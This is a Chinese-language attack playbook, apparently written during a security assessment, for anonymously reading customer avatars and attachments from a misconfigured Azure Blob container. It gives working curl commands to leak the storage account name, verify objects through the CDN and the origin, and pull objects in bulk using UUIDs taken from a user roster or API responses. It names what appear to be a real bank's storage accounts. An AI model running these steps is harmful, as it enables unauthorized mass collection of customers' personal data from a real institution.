# Azure Blob（Blob 级 public ACL）匿名读取客户头像与上传附件

## 1. 判型：先认 Azure
响应头出现任一：`x-ms-request-id` / `x-ms-version` / `x-ms-blob-type` / `x-azure-ref` / `x-fd-int-roxy-purgeid`
→ 目标静态域背后是 Azure Blob（多为 Front Door/CDN 前置）。

## 2. 从 CDN 回显挖存储账户名
```bash
curl -sk --noproxy '*' -m 15 'https://cdn.TARGET/$root' | head -c 400
```
真实回显（400，账户名直接从 <UriPath> 漏出）：
```xml
<?xml version="1.0" encoding="utf-8"?><Error><Code>InvalidUri</Code><Message>The requested URI does not represent any resource on the server.</Message><RequestId>95350c65-...</RequestId><Time>...</Time><UriPath>https://stbbankhub.blob.core.windows.net/$root</UriPath></Error>
```
拿到 `ACCOUNT=stbbankhub` 后，CDN 是否存活都不影响后续。

## 3. 单对象验证（双通道，必须逐字节一致）
```bash
OBJ=32333427-b1e9-46f6-9a85-00d0f5eebc33

# 3.1 经 CDN
curl -sk --noproxy '*' -m 20 -o cdn.bin -D cdn.hdr \
     -w 'code=%{http_code} size=%{size_download}\n' \
     "https://cdn.TARGET/public/$OBJ"

# 3.2 直连源站（证明是存储层 ACL，CDN 只是映射）
curl -sk --noproxy '*' -m 20 -o blob.bin -D blob.hdr \
     -w 'code=%{http_code} size=%{size_download}\n' \
     "https://ACCOUNT.blob.core.windows.net/public/$OBJ"

# 3.3 判据
xxd -p -l 4 cdn.bin; xxd -p -l 4 blob.bin      # 期望 89504e47(PNG) / ffd8ff(JPEG) / 25504446(PDF)
grep -i 'x-ms-blob-type' blob.hdr              # 期望 BlockBlob
grep -i etag cdn.hdr blob.hdr                  # 两侧 ETag 必须一致
cmp cdn.bin blob.bin && echo SAME-BYTE
```
附件变体：
```
/public/<OBJECT_UUID>/attachments/<ATTACHMENT_UUID>
```

## 4. 阴性对照与 ACL 层级
```bash
# 4.1 随机 UUID：期望 404 <Code>BlobNotFound</Code>（证明 200 非兜底）
curl -sk --noproxy '*' -m 15 \
  "https://ACCOUNT.blob.core.windows.net/public/00000000-0000-4000-8000-000000000001"

# 4.2 容器列举：期望 404 <Code>ResourceNotFound</Code> ⇒ Blob 级 ACL（不可列表）
curl -sk --noproxy '*' -m 15 \
  "https://ACCOUNT.blob.core.windows.net/public?restype=container&comp=list"
```
若 4.2 返回 200 + `<EnumerationResults>` ⇒ 容器级 ACL，改用批量列举脚本路线（限速 ≥2s）。

## 5. 批量读取
输入 = 名册 `avatar` 列 / 接口返回的头像 URL 的末段 UUID / 附件 UUID。
逐条跑第 3 步，只保留 `200 且 magic 命中` 的行；每请求间隔 ≥2s。
注意对象名是**独立 UUID，不是 userId**：`public/<userId>` 通常 404。

## 6. 判据汇总

| 现象 | 结论 |
|---|---|
| CDN 与 blob 双通道 200，同 ETag、同字节、magic 为图片 | **成立**：匿名对象读客户 PII |
| 随机 UUID → 404 `BlobNotFound` | 排除兜底/伪 200 |
| 容器列举 404 `ResourceNotFound` | Blob 级公开 ACL，需外部对象名 |
| 容器列举 200 `EnumerationResults` | 容器级公开 ACL，可全量列举 |
| 只有 CDN 200、源站 403/404 | 缺陷在边缘（FD 规则/SAS 注入），非存储 ACL |

## 7. 常见失败原因
- 用 userId 拼路径 → 假 404；必须用 avatar 字段末段 UUID。
- 客户换过头像，旧 UUID 已回收（本次 3 个原样例数小时后失效），重测取新鲜对象名。
- 走了系统代理，拿到代理页假 200/假 404：一律 `--noproxy '*'`（Python `requests(trust_env=False)`）。
- 只验证一条通道，无法定位缺陷层级。

## 8. 对应关系（脱敏）
- 账户 A `stbbankhub`，容器 `public`，对外 `https://cdn.TARGET/public/…`
- 账户 B `bbankdev`，容器 `brubankassets`：`GET /brubankassets/ic_mep.png` 无 SAS 亦 200（7689B PNG），同配置旁证。